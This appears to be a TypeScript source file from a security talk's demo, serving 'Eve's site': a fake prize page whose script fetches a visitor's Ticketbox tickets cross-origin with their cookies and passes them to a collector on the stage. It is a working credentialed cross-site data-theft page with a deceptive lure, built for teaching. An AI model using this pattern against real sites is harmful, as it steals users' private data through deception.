/**
 * Step 1's demo: Eve's own site, on a different origin from the talk, that reads Ticketbox's API
 * with whatever cookies the visitor's browser holds for it.
 *
 * Two origins on one server. On a laptop the stage is opened at http://localhost:5173 and Eve's
 * site is the same server at http://127.0.0.1:5173: a different host, so a different site as far
 * as the browser is concerned. In production set both addresses, each a domain pointing at this
 * service:
 *
 *   TALK_ORIGIN       the stage, for example https://security.talks.ben.sc
 *   TALK_EVE_ORIGIN   Eve's site, for example https://prizes.talks.ben.sc
 */
import type { Context } from 'hono';
import { escapeHtml } from './ticketbox/html.ts';

const LOCAL = /^(https?):\/\/(localhost|127\.0\.0\.1)(:\d+)?$/;

/** The origin the request was made to, as the browser saw it. */
function requestOrigin(c: Context): string {
  const host = c.req.header('x-forwarded-host') ?? c.req.header('host') ?? 'localhost';
  const proto = c.req.header('x-forwarded-proto') ?? new URL(c.req.url).protocol.replace(':', '');
  return `${proto}://${host}`;
}

/** Swap localhost for 127.0.0.1 and back, keeping the scheme and port. */
function otherLocal(origin: string): string | null {
  const match = LOCAL.exec(origin);
  if (!match) return null;
  return `${match[1]}://${match[2] === 'localhost' ? '127.0.0.1' : 'localhost'}${match[3] ?? ''}`;
}

/** Eve's origin, seen from the stage. */
export function eveOrigin(c: Context): string | null {
  return process.env.TALK_EVE_ORIGIN || otherLocal(requestOrigin(c));
}

/** The stage's origin, seen from Eve's site. */
function stageOrigin(c: Context): string | null {
  return process.env.TALK_ORIGIN || otherLocal(requestOrigin(c));
}

/**
 * Whether a request is Eve's site reading Alice's tickets. The gate in `app.ts` lets this one
 * request through without a presenter's device cookie, which a cross-site request never carries.
 * It is safe to: without Alice's session cookie, which only exists on the stage, it gets a 401.
 */
export function isEveReadingTickets(c: Context): boolean {
  const origin = c.req.header('origin');
  if (!origin || c.req.method !== 'GET' || !/^\/tb\/[ab]\/api\/tickets$/.test(c.req.path)) return false;
  return process.env.TALK_EVE_ORIGIN ? origin === process.env.TALK_EVE_ORIGIN : /^https?:\/\/127\.0\.0\.1(:\d+)?$/.test(origin);
}

/**
 * Eve's page. It asks Ticketbox for "your tickets" with the visitor's cookies, and if the answer
 * is readable, shows it and hands it to the stage, which files it in Eve's collector.
 */
export function evePage(c: Context): string {
  const target = stageOrigin(c);
  if (!target) return siteMissing(c);
  return `<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>You have won!</title>
<style>
  body { margin: 0; padding: 40px; font: 40px/1.3 system-ui, sans-serif; background: #fff7d6; color: #3b2a00; }
  h1 { font-size: 64px; margin: 0 0 24px; }
  .spinner { color: #8a6d00; }
  .stolen { background: #fff; border: 4px solid #e0b400; border-radius: 16px; padding: 24px; }
  .stolen h2 { font-size: 40px; margin: 0 0 12px; }
  .stolen li { margin-bottom: 12px; }
  .nothing { color: #8a6d00; }
</style>
</head>
<body>
<h1>Congratulations! You have won a free month.</h1>
<p id="out" class="spinner">Checking your eligibility…</p>
<script>
  const target = ${JSON.stringify(target)};
  const out = document.getElementById('out');
  fetch(target + '/tb/a/api/tickets', { credentials: 'include' })
    .then((response) => response.json())
    .then((data) => {
      const tickets = data.tickets || [];
      out.className = 'stolen';
      out.innerHTML = '<h2>Thanks! We found these on your Ticketbox account:</h2><ul></ul>';
      for (const ticket of tickets) {
        const item = document.createElement('li');
        item.textContent = '#' + ticket.id + ' ' + ticket.subject + ': ' + ticket.body;
        out.querySelector('ul').append(item);
      }
      parent.postMessage({ eve: JSON.stringify(tickets) }, target);
    })
    .catch(() => {
      out.className = 'nothing';
      out.textContent = 'Sorry, you are not eligible this time.';
    });
</script>
</body>
</html>`;
}

const siteMissing = (c: Context) => `<!doctype html><p>Eve's site needs a second address. Open the stage at http://localhost, or set TALK_ORIGIN and TALK_EVE_ORIGIN. Asked from ${escapeHtml(requestOrigin(c))}.</p>`;
